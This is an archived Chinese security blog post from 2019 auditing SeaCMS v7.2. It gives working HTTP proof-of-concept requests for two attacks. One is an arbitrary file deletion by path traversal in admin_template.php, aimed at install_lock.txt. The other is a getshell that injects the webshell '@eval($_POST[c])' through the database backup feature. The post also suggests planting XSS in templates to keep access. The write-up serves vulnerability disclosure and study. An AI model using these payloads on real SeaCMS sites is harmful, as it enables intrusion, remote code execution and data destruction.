---
title: Seacmsv7.2任意文件删除&Getshell | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/seacmsv72-anyfile-del-getshell
published_at: '2019-01-10'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- getshell
summary: 海洋cms是为解决站长核心需求而设计的视频内容管理系统，适用于各大视频站点，支持自定义模板和解析接口，是各大视频站长的不错选择之一。官方版本已经在2019年1月10日更新版本到v8.1，请尽快更新版本。
license: 版权归原作者所有
content_hash: sha256:55efd53b01e4463e583139168423f56611b5f4bc9558b5d796b6094c1996e80c
---

> **原文标题**：Seacmsv7.2任意文件删除&Getshell | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/seacmsv72-anyfile-del-getshell>
> **发布日期**：2019-01-10 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# Seacmsv7.2任意文件删除&Getshell

海洋cms是为解决站长核心需求而设计的视频内容管理系统，适用于各大视频站点，支持自定义模板和解析接口，是各大视频站长的不错选择之一。官方版本已经在2019年1月10日更新版本到v8.1，请尽快更新版本。

Y4er2019年1月10日3 分钟阅读

[#getshell](/tags/getshell/)

文章目录

[安装](#安装)[任意文件删除](#任意文件删除)[getshell](#getshell)

海洋cms是为解决站长核心需求而设计的视频内容管理系统，适用于各大视频站点，支持自定义模板和解析接口，是各大视频站长的不错选择之一。官方版本已经在2019年1月10日更新版本到v8.1，请尽快更新版本。

### 安装

![image.jpg](./images/01.webp)

版本信息查看

```http
http://127.0.0.1/seacms/data/admin/ver.txt
```

在安装完之后提示我后台地址为`http://127.0.0.1/seacms/shwpap`，可以看出后缀是随机命名的。
在网站目录搜索`重要`跟进代码

![image.jpg](./images/02.webp)

可以看到有一个`randomkeys(6)`方法，继续跟进

![image.jpg](./images/03.webp)

后台目录是由程序生成的随机6位字符，可以用burp爆破。不过基数过大，不建议。

![image.jpg](./images/04.webp)

### 任意文件删除

`seacms/shwpap/admin_template.php`

![image.jpg](./images/05.webp)

可以看到只允许操作路径前11位是`$dirTemplate`变量也就是`../templets`的文件，那么我们可以尝试用`../`来操作

![image.jpg](./images/06.webp)

通过edit可以读文件，但是因为程序中写死了，只能读取html、html、js、css、txt文件，不能读取php文件，实战中我们可以通过编辑模板插入xss维持权限。

我们尝试用`del`操作，删除`install\install_lock.txt`文件：

![image.jpg](./images/07.webp)

```http
GET /seacms/shwpap/admin_template.php?action=del&filedir=../templets/../install/install_lock.txt HTTP/1.1
Host: 127.0.0.1
Pragma: no-cache
Cache-Control: no-cache
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/70.0.3538.102 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8
Referer: http://127.0.0.1/seacms/shwpap/admin_template.php?action=custom
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8
Cookie: PHPSESSID=9vlafp1q6b4cro69qk7bhged06
Connection: close
```

### getshell

可上传类型程序写死，上传文件后缀名白名单写死，sql高级助手执行sql语句双waf，那么真正的突破口出现在备份上

![image.jpg](./images/08.webp)

备份完之后备份文件是php后缀，虽然避免了备份文件被下载，但是真正getshell的点也出在这了。

为了请求包简洁，我们只勾选一个表`sea_admin`，修改包中请求的`tablename`参数为我们的恶意代码，然后访问备份路径下的`config.php`文件就可以得到我们的shell了。
poc如下：

```http
POST /seacms/shwpap/ebak/phomebak.php HTTP/1.1
Host: 127.0.0.1
Content-Length: 260
Cache-Control: max-age=0
Origin: http://127.0.0.1
Upgrade-Insecure-Requests: 1
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/70.0.3538.102 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8
Referer: http://127.0.0.1/seacms/shwpap/ebak/ChangeTable.php?mydbname=seacms&keyboard=sea
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8
Cookie: PHPSESSID=9vlafp1q6b4cro69qk7bhged06
Connection: close

phome=DoEbak&mydbname=seacms&baktype=0&filesize=1024&bakline=1000&autoauf=1&bakstru=1&dbchar=utf8&bakdatatype=1&mypath=seacms_2019&insertf=replace&waitbaktime=0&readme=&tablename%5B%5D=@eval($_POST[c])&chkall=on&Submit=%E5%BC%80%E5%A7%8B%E5%A4%87%E4%BB%BD
```

![image.jpg](./images/09.webp)

注意看路径，以及代码的闭合状况。经过测试，`@eval($_POST[c])`是刚好可用的payload。

参考链接

1. <https://xz.aliyun.com/t/3805>
2. <https://www.seacms.net/doc/logs/>
3. <http://ahdx.down.chinaz.com/201901/seacms_v7.1.zip>

[← 上一篇**Python模块学习之Logging日志模块**](/posts/python-logging/)

[下一篇 →**CVE-2017-8570 自动化**](/posts/cve-2017-8570/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年5月16日6 分钟阅读

## [Trend Micro Mobile Security 认证绕过/文件上传/文件包含 RCE](/posts/trend-micro-mobile-security-rce/)

WFUser权限绕过+setcertificatesconfig文件上传+getWidgetPoolManager文件包含，很明显的组合拳。

[#CVE](/tags/CVE/)[#PHP](/tags/PHP/)[#getshell](/tags/getshell/)[#bypass](/tags/bypass/)[#upload](/tags/upload/)

[→](/posts/trend-micro-mobile-security-rce/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2019年1月7日2 分钟阅读

## [Niushop最新版 Getshell](/posts/niushop-getshell/)

Niushop开源商城采用thinkphp5.0+MySQL开发语言开发,完全开源商城系统,可以用于企业,个人建立自己的网上免费商城,支持开源微信商城,开源小程序,开源新零售。

[#getshell](/tags/getshell/)[#PHP](/tags/PHP/)

[→](/posts/niushop-getshell/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2018年12月16日2 分钟阅读

## [Phpcms2008 Type.php Getshell](/posts/phpcms2008-type-getshell/)

phpcms2008老版本type.php存在代码注入可直接getshell。不过版本过低，使用人数较少，影响范围较小，当作拓展思路不错。

[#getshell](/tags/getshell/)[#PHP](/tags/PHP/)

[→](/posts/phpcms2008-type-getshell/)
